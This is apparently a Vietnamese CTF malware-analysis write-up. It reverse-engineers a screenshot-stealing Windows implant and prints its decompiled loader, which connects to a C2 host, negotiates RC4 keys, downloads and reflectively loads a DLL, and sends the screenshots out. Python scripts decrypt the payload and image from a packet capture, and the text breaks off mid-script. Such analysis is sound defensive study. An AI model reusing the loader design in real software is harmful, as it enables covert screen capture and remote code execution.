Hàm main
![image](https://hackmd.io/_uploads/B144E0We7x.png)
Ta có antidebug ở đầu, nếu như bypass qua nhảy vào `sub_4033C0` thì vẫn không có được logic chính
![image](https://hackmd.io/_uploads/ByQuNCWgQl.png)

Tiến hành kiểm tra initterm thì ta có hàm loader sau: 
```cpp=
int loader()
{
  _DWORD *v0; // ebx
  int v1; // eax
  int v2; // esi
  int v3; // eax
  PADDRINFOA *v4; // edi
  int (__stdcall *v5)(const char *, const char *, int, int); // eax
  int v6; // eax
  PADDRINFOA v7; // eax
  int v8; // eax
  int v9; // ecx
  int v10; // eax
  int v11; // eax
  int v12; // esi
  int v13; // eax
  int v14; // esi
  int v15; // edi
  void *v16; // edi
  int v17; // esi
  int v18; // ebx
  int v19; // edi
  int v20; // eax
  int *v21; // esi
  int v22; // eax
  int v23; // eax
  int v24; // eax
  void *v26; // [esp+70h] [ebp-24h]
  unsigned int v27; // [esp+74h] [ebp-20h]
  int v28; // [esp+78h] [ebp-1Ch]
  _DWORD v29[2]; // [esp+8Ch] [ebp-8h] BYREF

  malloc(8u);
  sub_402720();
  v29[0] = 4;
  v0 = malloc(0x14u);
  v26 = dword_420398;
  *(_OWORD *)v0 = 0;
  v0[4] = 0;
  memset(v26, 0, 0x2CCu);
  v1 = dword_4203B0(0);
  dword_4203A4(v1);
  v2 = sub_401480();
  v3 = (*(int (__stdcall **)(int, int))(v2 + 456))(514, v2);
  *(_DWORD *)(v2 + 444) = v3;
  if ( v3 )
    ExitProcess(1u);
  *(_DWORD *)(v2 + 412) = 0;
  v4 = (PADDRINFOA *)(v2 + 404);
  *(_DWORD *)(v2 + 428) = 0;
  *(_DWORD *)(v2 + 432) = 0;
  *(_DWORD *)(v2 + 436) = 0;
  *(_DWORD *)(v2 + 440) = 0;
  v5 = *(int (__stdcall **)(const char *, const char *, int, int))(v2 + 460);
  *(_DWORD *)(v2 + 416) = 0;
  *(_DWORD *)(v2 + 420) = 1;
  *(_DWORD *)(v2 + 424) = 6;
  v6 = v5("192.168.89.136", "31337", v2 + 412, v2 + 404);
  *(_DWORD *)(v2 + 444) = v6;
  if ( v6 )
    goto LABEL_4;
  v7 = *v4;
  *(_DWORD *)(v2 + 408) = *v4;
  if ( v7 )
  {
    while ( 1 )
    {
      v8 = (*(int (__stdcall **)(int, int, int))(v2 + 464))(v7->ai_family, v7->ai_socktype, v7->ai_protocol);
      *(_DWORD *)(v2 + 400) = v8;
      (*(void (__stdcall **)(int, int, int, int, int))(v2 + 468))(v8, 0xFFFF, 4101, v2 + 452, 4);
      v9 = *(_DWORD *)(v2 + 400);
      if ( v9 == -1 )
        break;
      v10 = (*(int (__stdcall **)(int, _DWORD, _DWORD))(v2 + 476))(
              v9,
              *(_DWORD *)(*(_DWORD *)(v2 + 408) + 24),
              *(_DWORD *)(*(_DWORD *)(v2 + 408) + 16));
      *(_DWORD *)(v2 + 444) = v10;
      if ( v10 == -1 )
      {
        (*(void (__stdcall **)(_DWORD))(v2 + 480))(*(_DWORD *)(v2 + 400));
        v11 = *(_DWORD *)(v2 + 408);
        *(_DWORD *)(v2 + 400) = -1;
        v7 = *(PADDRINFOA *)(v11 + 28);
        *(_DWORD *)(v2 + 408) = v7;
        if ( v7 )
          continue;
      }
      goto LABEL_9;
    }
LABEL_4:
    (*(void (**)(void))(v2 + 472))();
    ExitProcess(1u);
  }
LABEL_9:
  freeaddrinfo(*v4);
  if ( *(_DWORD *)(sub_401480() + 400) != -1 )
  {
    v12 = sub_401480();
    if ( !(*(int (__stdcall **)(_DWORD, _DWORD *, int, _DWORD))(v12 + 488))(*(_DWORD *)(v12 + 400), v0, 512, 0) )
    {
      *(_DWORD *)(v12 + 400) = 0;
      *(_BYTE *)(v12 + 496) = 0;
    }
    v13 = sub_401480();
    (*(void (__stdcall **)(_DWORD, _DWORD *, int, _DWORD))(v13 + 484))(*(_DWORD *)(v13 + 400), v29, 1, 0);
    v29[0] = strlen((const char *)sub_402920());
    sub_4029C0(v0);
    strlen((const char *)sub_402920());
    sub_402920();
    sub_4029C0(v0);
    v14 = dword_4203B4 + 4;
    v15 = sub_401480();
    if ( !(*(int (__stdcall **)(_DWORD, int, int, _DWORD))(v15 + 488))(*(_DWORD *)(v15 + 400), v14, 4, 0) )
    {
      *(_DWORD *)(v15 + 400) = 0;
      *(_BYTE *)(v15 + 496) = 0;
    }
    v16 = malloc(*(_DWORD *)(dword_4203B4 + 4));
    v17 = *(_DWORD *)(dword_4203B4 + 4);
    *(_DWORD *)(dword_4203B4 + 8) = v16;
    v18 = sub_401480();
    if ( !(*(int (__stdcall **)(_DWORD, void *, int, _DWORD))(v18 + 488))(*(_DWORD *)(v18 + 400), v16, v17, 0) )
    {
      *(_DWORD *)(v18 + 400) = 0;
      *(_BYTE *)(v18 + 496) = 0;
    }
    v27 = strlen((const char *)sub_402920());
    v19 = dword_4203B4;
    v28 = *(_DWORD *)(dword_4203B4 + 8);
    v20 = sub_402920();
    sub_402620(v20, v27, v28);
    v21 = (int *)dword_4203B4;
    v22 = sub_401F00(*(_DWORD *)(v19 + 8), *(_DWORD *)(v19 + 4));
    *v21 = v22;
    if ( !v22 )
      sub_401600("Can't load library from memory.\n");
    if ( !*(_DWORD *)dword_4203B4 )
    {
      _loaddll((char *)0xFFFFFFFF);
      JUMPOUT(0x4033B3);
    }
    dword_420394 = sub_402720();
    v29[1] = *(_DWORD *)dword_420394 / (unsigned int)dword_41F8B0;
    v23 = sub_402920();
    sub_4029C0(v23);
  }
  dword_42039C(1, sub_402E80);
  v24 = dword_4203B0(5);
  dword_4203A4(v24);
  return 0;
}
```
Đầu tiên chương trình gọi `sub_402720`:
![image](https://hackmd.io/_uploads/HJOhD_egml.png)
Ở đây do vài trick anti-disass nên không gen được mã C, nhưng không sao lắm khi ta có thể debug xem nó làm gì , ở đây nó gọi các api sau
![image](https://hackmd.io/_uploads/ryCGROegXe.png)
![image](https://hackmd.io/_uploads/S187Ruxgml.png)
![image](https://hackmd.io/_uploads/Syi7RdelQe.png)
![image](https://hackmd.io/_uploads/BJC70dleQl.png)
![image](https://hackmd.io/_uploads/rJVNAOegXg.png)

Tổng quan thì hàm này sẽ là hàm chụp màn hình, tạo ảnh BMP-24 bit .

Tiếp đến chương trình gọi : `sub_401480`
![image](https://hackmd.io/_uploads/ry4SQFxgQg.png)
Tại đây các API liên quan tới mạng đến mạng sẽ được qua hàm custom  `API_resolve` 
![image](https://hackmd.io/_uploads/BJiBBYxeml.png)
sau khi debug, ta có các api sau
![image](https://hackmd.io/_uploads/S1LjPYlxXg.png)
Tuy nhiên lúc này hàm `Loader` vẫn rất khó đọc kiểu `v2+0x400` nên ta sẽ cần tạo struct 
Vào tab `local types`, `add types` chọn C syntax, rồi cop đoạn sau vào ( tài trợ bởi gpt)
```cpp=

typedef struct NetworkContext
{
    WSADATA wsaData;                 // 0x000
    SOCKET sock;                     // 0x190
    struct addrinfo *result;         // 0x194
    unsigned int unknown_198;        // 0x198
    struct addrinfo hints;           // 0x19C
    int lastError;                   // 0x1BC
    int unknown_1C0;                 // 0x1C0
    int unknown_1C4;                 // 0x1C4

    int (__stdcall *pWSAStartup)(
        unsigned short wVersionRequested,
        WSADATA *lpWSAData
    );                              // 0x1C8

    int (__stdcall *pGetAddrInfo)(
        const char *node,
        const char *service,
        const struct addrinfo *hints,
        struct addrinfo **result
    );                              // 0x1CC

    SOCKET (__stdcall *pSocket)(
        int af,
        int type,
        int protocol
    );                              // 0x1D0

    int (__stdcall *pSetSockOpt)(
        SOCKET s,
        int level,
        int optname,
        const char *optval,
        int optlen
    );                              // 0x1D4

    int (__stdcall *pWSACleanup)(
        void
    );                              // 0x1D8

    int (__stdcall *pConnect)(
        SOCKET s,
        const struct sockaddr *name,
        int namelen
    );                              // 0x1DC

    int (__stdcall *pCloseSocket)(
        SOCKET s
    );                              // 0x1E0

    int (__stdcall *pSend)(
        SOCKET s,
        const char *buf,
        int len,
        int flags
    );                              // 0x1E4

    int (__stdcall *pRecv)(
        SOCKET s,
        char *buf,
        int len,
        int flags
    );                              // 0x1E8

    int (__stdcall *pShutdown)(
        SOCKET s,
        int how
    );                              // 0x1EC

    unsigned char flag;             // 0x1F0
    unsigned char padding[3];       // 0x1F1

} NetworkContext;

```
Quay lại hàm `sub_401480 `, y rồi chọn như sau
![image](https://hackmd.io/_uploads/B1FSYYllQe.png)
lúc này IDA đã nhận diện được cái hàm nên dễ đọc hơn nhiều 
```cpp=
int loader()
{
  char *v0; // ebx
  int v1; // eax
  NetworkContext *inited; // esi
  int v3; // eax
  PADDRINFOA *p_result; // edi
  int (__stdcall *pGetAddrInfo)(const char *, const char *, const struct addrinfo *, struct addrinfo **); // eax
  int v6; // eax
  PADDRINFOA v7; // eax
  int v8; // eax
  SOCKET sock; // ecx
  int v10; // eax
  unsigned int unknown_198; // eax
  NetworkContext *v12; // esi
  NetworkContext *v13; // eax
  int v14; // esi
  int v15; // esi
  NetworkContext *v16; // edi
  char *v17; // edi
  int v18; // esi
  NetworkContext *v19; // ebx
  int v20; // edi
  int v21; // eax
  int *v22; // esi
  int v23; // eax
  const char *v24; // eax
  int v25; // eax
  void *v27; // [esp+70h] [ebp-24h]
  unsigned int v28; // [esp+74h] [ebp-20h]
  int v29; // [esp+78h] [ebp-1Ch]
  _DWORD v30[2]; // [esp+8Ch] [ebp-8h] BYREF

  malloc(8u);
  Screenshot();                                 // chụp ảnh
  v30[0] = 4;
  v0 = (char *)malloc(0x14u);
  v27 = dword_60398;
  *(_OWORD *)v0 = 0;
  *((_DWORD *)v0 + 4) = 0;
  memset(v27, 0, 0x2CCu);
  v1 = dword_603B0(0);
  dword_603A4(v1);
  inited = init_network();                      // init mạng
  v3 = inited->pWSAStartup(514u, &inited->wsaData);
  inited->lastError = v3;
  if ( v3 )
    ExitProcess(1u);
  inited->hints.ai_flags = 0;
  p_result = &inited->result;
  inited->hints.ai_addrlen = 0;
  inited->hints.ai_canonname = nullptr;
  inited->hints.ai_addr = nullptr;
  inited->hints.ai_next = nullptr;
  pGetAddrInfo = inited->pGetAddrInfo;
  inited->hints.ai_family = 0;
  inited->hints.ai_socktype = 1;
  inited->hints.ai_protocol = 6;
  v6 = pGetAddrInfo("192.168.89.136", "31337", &inited->hints, &inited->result);
  inited->lastError = v6;
  if ( v6 )
    goto LABEL_4;
  v7 = *p_result;
  inited->unknown_198 = (unsigned int)*p_result;
  if ( v7 )
  {
    while ( 1 )
    {
      v8 = inited->pSocket(v7->ai_family, v7->ai_socktype, v7->ai_protocol);
      inited->sock = v8;
      inited->pSetSockOpt(v8, 0xFFFF, 4101, (const char *)&inited->unknown_1C4, 4);
      sock = inited->sock;
      if ( sock == -1 )
        break;
      v10 = inited->pConnect(
              sock,
              *(const struct sockaddr **)(inited->unknown_198 + 24),
              *(_DWORD *)(inited->unknown_198 + 16));
      inited->lastError = v10;
      if ( v10 == -1 )
      {
        inited->pCloseSocket(inited->sock);
        unknown_198 = inited->unknown_198;
        inited->sock = -1;
        v7 = *(PADDRINFOA *)(unknown_198 + 28);
        inited->unknown_198 = (unsigned int)v7;
        if ( v7 )
          continue;
      }
      goto LABEL_9;
    }
LABEL_4:
    inited->pWSACleanup();
    ExitProcess(1u);
  }
LABEL_9:
  freeaddrinfo(*p_result);
  if ( init_network()->sock != -1 )
  {
    v12 = init_network();
    if ( !v12->pRecv(v12->sock, v0, 512, 0) )
    {
      v12->sock = 0;
      v12->flag = 0;
    }
    v13 = init_network();
    v13->pSend(v13->sock, (const char *)v30, 1, 0);
    v30[0] = strlen((const char *)sub_42920());
    sub_429C0(4, v0);
    v14 = strlen((const char *)sub_42920());
    sub_42920();
    sub_429C0(v14, v0);
    v15 = dword_603B4 + 4;
    v16 = init_network();
    if ( !v16->pRecv(v16->sock, (char *)v15, 4, 0) )
    {
      v16->sock = 0;
      v16->flag = 0;
    }
    v17 = (char *)malloc(*(_DWORD *)(dword_603B4 + 4));
    v18 = *(_DWORD *)(dword_603B4 + 4);
    *(_DWORD *)(dword_603B4 + 8) = v17;
    v19 = init_network();
    if ( !v19->pRecv(v19->sock, v17, v18, 0) )
    {
      v19->sock = 0;
      v19->flag = 0;
    }
    v28 = strlen((const char *)sub_42920());
    v20 = dword_603B4;
    v29 = *(_DWORD *)(dword_603B4 + 8);
    v21 = sub_42920();
    sub_42620(v21, v28, v29);
    v22 = (int *)dword_603B4;
    v23 = sub_41F00(*(_DWORD *)(v20 + 8), *(_DWORD *)(v20 + 4));
    *v22 = v23;
    if ( !v23 )
      sub_41600("Can't load library from memory.\n");
    if ( !*(_DWORD *)dword_603B4 )
    {
      _loaddll((char *)0xFFFFFFFF);
      JUMPOUT(0x433B3);
    }
    dword_60394 = Screenshot();
    v30[1] = *(_DWORD *)dword_60394 / (unsigned int)dword_5F8B0;
    v24 = (const char *)sub_42920();
    sub_429C0(4, v24);
  }
  dword_6039C(1, sub_42E80);
  v25 = dword_603B0(5);
  dword_603A4(v25);
  return 0;
}
```
Chương trình thực hiện kết nối TCP đến C2
![image](https://hackmd.io/_uploads/Sy_MFH-xmg.png)
![image](https://hackmd.io/_uploads/HyWNKrWeQe.png)
Sau khi kết nối thành công , malware gọi `recv` để nhận dữ liệu từ C2, rồi gửi lại 1 byte `0x04` phản hồi .
![image](https://hackmd.io/_uploads/ByCLm8ZeQe.png)
Sau đó malware gọi hàm `random_64()` để sinh một khóa ngẫu nhiên dài 64 byte phục vụ quá trình giao tiếp với C2, hàm này sẽ sinh khóa tại lần đầu , những lần sau sẽ được lưu trong biến global `dword_60360` .
![image](https://hackmd.io/_uploads/BkEuVU-x7g.png)
![image](https://hackmd.io/_uploads/HyatVIbe7g.png)
Hàm `RC4_send()` được malware sử dụng để mã hóa dữ liệu trước khi gửi tới máy chủ C2. Sau mỗi lần gửi, malware tạm dừng thực thi trong 30 mili giây bằng hàm `Sleep()`.
Quay lại hàm `loader` thì ta có thể xác nhận đây là quá trình malware trao đổi thông tin khóa với C2.
Khóa ban đầu do C2 cung cấp được sử dụng để bảo vệ quá trình trao đổi khóa phiên mới. Khóa phiên do `random_64()` tạo ra sau đó được sử dụng để giải mã payload nhận từ C2. 
![image](https://hackmd.io/_uploads/ryajULZxmx.png)
![image](https://hackmd.io/_uploads/ryuYtU-xXg.png)
Sau đó, malware tiếp tục nhận 4 byte dữ liệu từ C2 để xác định kích thước payload cần tải, cấp phát động rồi nhận payload từ C2 sau đó giải mã payload = rc4, nạp vào bộ nhớ bằng hàm custom `Reflective_PE_Loader`. 
## payload
Sau khi biết được 
```python=
#!/usr/bin/env python3
import hashlib
import socket
import struct
from pathlib import Path

def rc4(key, data):
    if not key:
        raise ValueError("Empty key")
    s = list(range(256))
    j = 0
    for i in range(256):
        j = (j + s[i] + key[i % len(key)]) & 255
        s[i], s[j] = s[j], s[i]
    i = j = 0
    out = bytearray()
    for x in data:
        i = (i + 1) & 255
        j = (j + s[i]) & 255
        s[i], s[j] = s[j], s[i]
        out.append(x ^ s[(s[i] + s[j]) & 255])
    return bytes(out)

def packets(path):
    data = path.read_bytes()
    off = 0
    links = []
    while off + 12 <= len(data):
        kind, n = struct.unpack_from("<II", data, off)
        if n < 12 or n % 4 or off + n > len(data):
            raise ValueError(f"Invalid PCAPNG block at {off}")
        if struct.unpack_from("<I", data, off+n-4)[0] != n:
            raise ValueError("Block length mismatch")
        if kind == 0x0A0D0D0A:
            if data[off+8:off+12] != b"\x4d\x3c\x2b\x1a":
                raise ValueError("Only little-endian PCAPNG supported")
            links = []
        elif kind == 1:
            links.append(struct.unpack_from("<H", data, off+8)[0])
        elif kind == 6:
            interface, _, _, caplen, _ = struct.unpack_from("<IIIII", data, off+8)
            if links[interface] == 1:
                yield data[off+28:off+28+caplen]
        off += n

def segments(path, server, port, client, client_port):
    c2s, s2c = [], []
    for p in packets(path):
        if len(p) < 14:
            continue
        eth, pos = int.from_bytes(p[12:14], "big"), 14
        while eth in (0x8100, 0x88a8) and len(p) >= pos+4:
            eth = int.from_bytes(p[pos+2:pos+4], "big")
            pos += 4
        if eth != 0x0800 or len(p) < pos+20 or p[pos+9] != 6:
            continue
        ihl = (p[pos] & 15)*4
        total = int.from_bytes(p[pos+2:pos+4], "big")
        if ihl < 20 or len(p) < pos+total:
            continue
        if int.from_bytes(p[pos+6:pos+8], "big") & 0x3fff:
            continue
        src = socket.inet_ntoa(p[pos+12:pos+16])
        dst = socket.inet_ntoa(p[pos+16:pos+20])
        t = p[pos+ihl:pos+total]
        if len(t) < 20:
            continue
        sp, dp, seq = struct.unpack_from("!HHI", t)
        th = (t[12] >> 4)*4
        if th < 20 or th > len(t):
            continue
        payload = t[th:]
        if not payload:
            continue
        if (src, sp, dst, dp) == (client, client_port, server, port):
            c2s.append((seq, payload))
        elif (src, sp, dst, dp) == (server, port, client, client_port):
            s2c.append((seq, payload))
    return reassemble(c2s), reassemble(s2c)

def reassemble(parts):
    if not parts:
        raise ValueError("No TCP payload in selected direction")
    parts.sort(key=lambda item: item[0])
    start = end = parts[0][0]
    result = bytearray()
    for seq, data in parts:
        if seq > end:
            raise ValueError(f"TCP gap at sequence {end}")
        overlap = min(len(data), end-seq)
        if overlap and result[seq-start:seq-start+overlap] != data[:overlap]:
            raise ValueError("Conflicting TCP overlap")
        if overlap < len(data):
            result.extend(data[overlap:])
            end = seq + len(data)
    return bytes(result)

def main():
    folder = Path(__file__).resolve().parent
    capture = folder / "record.pcapng"
    output = folder / "stage2.dll.bin"
    if not capture.is_file():
        raise SystemExit(f"Capture not found: {capture}")
    c, s = segments(capture, "192.168.89.136", 31337, "192.168.89.1", 51392)
    # Capture-specific framing; not a general C2 client.
    key_len = 17
    if len(s) < key_len+4 or len(c) < 5 or c[0] != 4:
        raise ValueError("Unexpected capture framing")
    key = s[:key_len]
    key_size = int.from_bytes(rc4(key, c[1:5]), "little")
    if key_size != 64 or len(c) < 5+key_size:
        raise ValueError("Unexpected session-key size")
    session = rc4(key, c[5:5+key_size])
    if not all(65 <= x <= 90 or 97 <= x <= 122 for x in session):
        raise ValueError("Unexpected session-key characters")
    size = int.from_bytes(s[key_len:key_len+4], "little")
    start = key_len+4
    if size < 64 or size > len(s)-start:
        raise ValueError("Invalid or truncated PE size")
    image = rc4(session, s[start:start+size])
    if image[:2] != b"MZ":
        raise ValueError("Missing MZ signature")
    pe = int.from_bytes(image[60:64], "little")
    if pe+24 > len(image) or image[pe:pe+4] != b"PE\x00\x00":
        raise ValueError("Missing PE signature")
    machine, sections = struct.unpack_from("<HH", image, pe+4)
    characteristics = struct.unpack_from("<H", image, pe+22)[0]
    if not characteristics & 0x2000:
        raise ValueError("Recovered PE is not marked as a DLL")
    # Exclusive creation avoids overwriting existing evidence.
    if output.exists():
        if output.read_bytes() != image:
            raise SystemExit(f"Refusing to overwrite different file: {output}")
    else:
        with output.open("xb") as f:
            f.write(image)
    print("Size:", len(image))
    print("Machine:", hex(machine))
    print("Sections:", sections)
    print("SHA256:", hashlib.sha256(image).hexdigest())
    print("Saved (do not execute):", output)

if __name__ == "__main__":
    main()
```
Script tự động đọc record.pcapng, giải mã RC4, kiểm tra PE header và xuất file stage2.dll.
```cpp=
int __cdecl gen0(const char *a1)
{
  int v1; // esi
  int result; // eax
  int v3; // ecx
  int v4; // edi
  const char *v5; // edx
  char v6; // al

  v1 = strlen(a1);
  result = sub_10001210(v1 + 1);
  v3 = 0;
  v4 = result;
  if ( v1 <= 0 )
  {
    *(_BYTE *)(result + v1) = 0;
  }
  else
  {
    v5 = &a1[v1 - 1];
    do
    {
      v6 = *v5--;
      *(_BYTE *)(v3 + v4) = v6;
      ++v3;
    }
    while ( v3 < v1 );
    *(_BYTE *)(v4 + v1) = 0;
    return v4;
  }
  return result;
}
```

```cpp=
int __cdecl gen1(const char *a1)
{
  const char *v1; // edi
  int v2; // esi
  int result; // eax
  int v4; // ebx
  int (__cdecl *v5)(int); // ecx
  int v6; // ebx
  int v7; // esi
  bool v8; // zf
  char v9; // al
  int v10; // eax
  char v11; // cl
  int v12; // [esp-4h] [ebp-2Ch]
  int v13; // [esp+Ch] [ebp-1Ch]
  int v14; // [esp+10h] [ebp-18h]

  v1 = a1;
  v2 = strlen(a1);
  v14 = v2;
  result = sub_10001210(v2 + 1);
  v4 = result;
  v13 = result;
  if ( v2 > 0 )
  {
    v5 = islower;
    v6 = v2;
    v7 = result - (_DWORD)a1;
    while ( 1 )
    {
      v8 = v5(*v1) == 0;
      v12 = *v1;
      if ( !v8 )
        break;
      v10 = isupper(v12);
      v11 = *v1;
      if ( v10 )
      {
        v9 = tolower(v11);
        goto LABEL_7;
      }
LABEL_8:
      (v1++)[v7] = v11;
      v5 = islower;
      if ( !--v6 )
      {
        v4 = v13;
        result = v13;
        v2 = v14;
        goto LABEL_10;
      }
    }
    v9 = toupper(v12);
LABEL_7:
    v11 = v9;
    goto LABEL_8;
  }
LABEL_10:
  *(_BYTE *)(v4 + v2) = 0;
  return result;
}
```
```cpp=
_BYTE *__cdecl gen2(const char *a1)
{
  signed int v1; // esi
  _BYTE *v2; // edx
  int i; // ecx

  v1 = strlen(a1);
  v2 = (_BYTE *)sub_10001210(v1 + 1);
  *v2 = a1[v1 - 1];
  for ( i = 1; i < v1; ++i )
    v2[i] = a1[i - 1];
  v2[v1] = 0;
  return v2;
}
```
```cpp=
int __cdecl gen3(const char *a1)
{
  int v1; // esi
  int result; // eax
  int v3; // ebx
  _BYTE *v4; // edi
  char v5; // cl
  char v6; // dl
  const char *v7; // [esp+10h] [ebp-4h]

  v1 = strlen(a1);
  result = sub_10001210(v1 + 1);
  if ( v1 > 0 )
  {
    v7 = &a1[-result];
    v3 = v1;
    v4 = (_BYTE *)result;
    do
    {
      v5 = v4[(_DWORD)v7];
      if ( (unsigned __int8)(v5 - 65) > 0x19u )
      {
        if ( (unsigned __int8)(v5 - 97) > 0x19u )
          v6 = v4[(_DWORD)v7];
        else
          v6 = (v5 - 84) % 26 + 97;
      }
      else
      {
        v6 = (v5 - 52) % 26 + 65;
      }
      *v4++ = v6;
      --v3;
    }
    while ( v3 );
  }
  *(_BYTE *)(result + v1) = 0;
  return result;
}
```
bên trong dll này sẽ có các hàm export như trên 
![image](https://hackmd.io/_uploads/r1AuzDZlml.png)
Các hàm này sẽ có nhiệm vụ như sau:
- gen0 : đảo ngược chuỗi.
- gen1 : đảo ngược chữ Hoa thành thường và ngược lại.
- gen2 : Lấy kí tự cuối đảo lên vị trí đầu.
- gen3 : ROT13.

Quay lại với malware 
![image](https://hackmd.io/_uploads/r1ee4P-emx.png)
Sau khi chụp màn hình và chia kích thước, malware tiếp tục mã hóa và gửi cho C2, rồi đăng kí`RtlAddVectoredExceptionHandler` với `handler: sub_C12E80`
```cpp=
LONG __stdcall handler(struct _EXCEPTION_POINTERS *ExceptionInfo)
{
  DWORD ExceptionCode; // eax
  _DWORD *v2; // eax
  NetworkContext *inited; // esi
  void *v5; // edx
  PCONTEXT ContextRecord; // eax
  DWORD Eip; // ecx
  DWORD v8; // ecx
  char v9; // [esp+13h] [ebp-1h] BYREF

  if ( init_network()->sock == -1 || !*(_DWORD *)dword_C303B4 )
  {
    ExceptionInfo->ContextRecord->Eip += 5;
    return -1;
  }
  ExceptionCode = ExceptionInfo->ExceptionRecord->ExceptionCode;
  if ( ExceptionCode == 0xC0000005 )            // EXCEPTION_ACCESS_VIOLATION
  {
    v2 = (_DWORD *)dword_C30394;
    qmemcpy(dword_C30398, ExceptionInfo->ContextRecord, 0x2CCu);
    if ( dword_C3035C <= (int)(*v2 / (unsigned int)dword_C2F8B0) )
    {
      inited = init_network();
      if ( !inited->pRecv(inited->sock, &v9, 1, 0) )
      {
        inited->sock = 0;
        inited->flag = 0;
      }
      switch ( v9 )
      {
        case 0:
          ExceptionInfo->ContextRecord->Eip = (DWORD)gen0;
          return -1;
        case 1:
          ExceptionInfo->ContextRecord->Eip = (DWORD)gen1;
          return -1;
        case 2:
          ExceptionInfo->ContextRecord->Eip = (DWORD)gen2;
          return -1;
        case 3:
          ExceptionInfo->ContextRecord->Eip = (DWORD)gen3;
          return -1;
      }
    }
    return -1;
  }
  if ( ExceptionCode != 0x80000003 )            // EXCEPTION_BREAKPOINT
    return -1;
  v5 = dword_C30398;
  if ( !*((_DWORD *)dword_C30398 + 46) )
    return -1;
  qmemcpy(ExceptionInfo->ContextRecord, dword_C30398, sizeof(CONTEXT));
  ContextRecord = ExceptionInfo->ContextRecord;
  Eip = ContextRecord->Eip;
  if ( dword_C2F8B0 )
    v8 = Eip - 2;
  else
    v8 = Eip + 5;
  ContextRecord->Eip = v8;
  memset(v5, 0, 0x2CCu);
  return -1;
}
```
Xem hàm `gen0` 
![image](https://hackmd.io/_uploads/BkqN1AbgQg.png)


Ta thấy `GetProcAddress_custom`  được gọi kèm với `gen0` => chương trình gọi các hàm `gen` trong dll, rồi biến đổi khóa rc4 , sau đó kich thước ảnh sẽ được chia thành nhiều block nhỏ, kích thước 0xFFFFF (1048575 byte), mã hóa rc4 với khóa mới rồi gửi lại C2
Tổng quan : 
```
1. Đăng kí ngoại lệ VEH
2. Chụp ảnh màn hình lưu dưới dạng BMP
3. Chia ra thành nhiều block để gửi
4. Nhận 1 byte command từ C2.
5. Dựa vào lệnh nhận được sẽ vào các gen0123.
6. Lấy key ban đầu đưa vào các gen0123 ra key mới.
7. Mã hóa rc4 4 byte kích thước với key mới rồi gửi 4 byte kích thước (0FFFFFh) cho C2
8. Mã hóa rc4 các block ảnh với key mới rồi gửi các block ảnh đi.
9. Tiếp tục gây ra ngoại lệ rồi quay lại bước 4, tiếp tục cho đến khi hết ảnh.
```
Đối chiếu với file Pcap:
![image](https://hackmd.io/_uploads/r1yDJRbeXx.png)
```python=
import struct
import socket
from pathlib import Path

BASE_DIR = Path(__file__).resolve().parent
PCAPNG_FILE = BASE_DIR / 'record.pcapng'
OUT_BMP = BASE_DIR / 'recovered_screen.bmp'
OUT_BIN = BASE_DIR / 'recovered_screen.bin'

CLIENT_IP = '192.168.89.1'
CLIENT_PORT = 51392
SERVER_IP = '192.168.89.136'
SERVER_PORT = 31337

SESSION_KEY = b'WTPjWbJafqNPqrZFswaijmyVKMddOrKzukegbVDpXJqDfulPDmDwDasqTwxvibnM'
BANNER = b"I'm_4_Gat3_K33per"


def rc4_crypt(data: bytes, key: bytes) -> bytes:
    s = list(range(256))
    j = 0
    for i in range(256):
        j = (j + s[i] + key[i % len(key)]) & 0xFF
        s[i], s[j] = s[j], s[i]

    i = j = 0
    out = bytearray()
    for b in data:
        i = (i + 1) & 0xFF
        j = (j + s[i]) & 0xFF
        s[i], s[j] = s[j], s[i]
        out.append(b ^ s[(s[i] + s[j]) & 0xFF])
    return bytes(out)


def gen0(s: bytes) -> bytes:
    return s[::-1]


def gen1(s: bytes) -> bytes:
    out = bytearray()
    for c in s:
        ch = chr(c)
        if 'a' <= ch <= 'z':
            out.append(ord(ch.upper()))
        elif 'A' <= ch <= 'Z':
            out.append(ord(ch.lower()))
        else:
            out.append(c)
    return bytes(out)


def gen2(s: bytes) -> bytes:
    return s[-1:] + s[:-1] if s else s


def gen3(s: bytes) -> bytes:
    out = bytearray()
    for c in s:
        ch = chr(c)
        if 'A' <= ch <= 'Z':
            out.append((c - ord('A') + 13) % 26 + ord('A'))
        elif 'a' <= ch <= 'z':
            out.append((c - ord('a') + 13) % 26 + ord('a'))
        else:
            out.append(c)
    return bytes(out)


GEN = {0: gen0, 1: gen1, 2: gen2, 3: gen3}


def parse_pcapng_packets(path):
    """Minimal parser for pcapng Enhanced Packet Blocks."""
    data = Path(path).read_bytes()
    off = 0
    packets = []
    while off + 12 <= len(data):
        block_type, block_len = struct.unpack_from('<II', data, off)
        if block_len < 12 or off + block_len > len(data):
            break
        body = data[off + 8:off + block_len - 4]
        if block_type == 0x00000006 and len(body) >= 20:
            iface_id, ts_hi, ts_lo, caplen, origlen = struct.unpack_from('<IIIII', body, 0)
            packets.append(body[20:20 + caplen])
        off += block_len
    return packets


def parse_ipv4_tcp(pkt: bytes):
    """Ethernet -> IPv4 -> TCP parser."""
    if len(pkt) < 14:
        return None
    eth_type = struct.unpack('!H', pkt[12:14])[0]
    if eth_type != 0x0800:
        return None
    ip = pkt[14:]
    if len(ip) < 20:
        return None
    version = ip[0] >> 4
    ihl = (ip[0] & 0x0F) * 4
    if version != 4 or len(ip) < ihl:
        return None
    if ip[9] != 6:
        return None
    src_ip = socket.inet_ntoa(ip[12:16])
    dst_ip = socket.inet_ntoa(ip[16:20])
    tcp = ip[ihl:]
    if len(tcp) < 20:
        return None
    src_port, dst_port = struct.unpack('!HH', tcp[:4])
    data_offset = ((tcp[12] >> 4) & 0xF) * 4
    if len(tcp) < data_offset:
        return None
    payload = tcp[data_offset:]
    return src_ip, src_port, dst_ip, dst_port, payload


def collect_conversation_packets(path):
    packets = parse_pcapng_packets(path)
    conv = []
    for i, raw in enumerate(packets):
        parsed = parse_ipv4_tcp(raw)
        if not parsed:
            continue
        src_ip, src_port, dst_ip, dst_port, payload = parsed
        if not payload:
            continue
        if (src_ip == CLIENT_IP and src_port == CLIENT_PORT
                and dst_ip == SERVER_IP and dst_port == SERVER_PORT):
            conv.append(('c2s', payload, i))
        elif (src_ip == SERVER_IP and src_port == SERVER_PORT
                and dst_ip == CLIENT_IP and dst_port == CLIENT_PORT):
            conv.append(('s2c', payload, i))
    return conv


def find_stage2_end(conv):
    banner_idx = None
    for idx, (direction, payload, pktno) in enumerate(conv):
        if direction == 's2c' and BANNER in payload:
            banner_idx = idx
            break
    if banner_idx is None:
        raise RuntimeError('Khong tim thay banner tu server.')

    size_idx = None
    stage2_size = None
    for idx in range(banner_idx + 1, len(conv)):
        direction, payload, pktno = conv[idx]
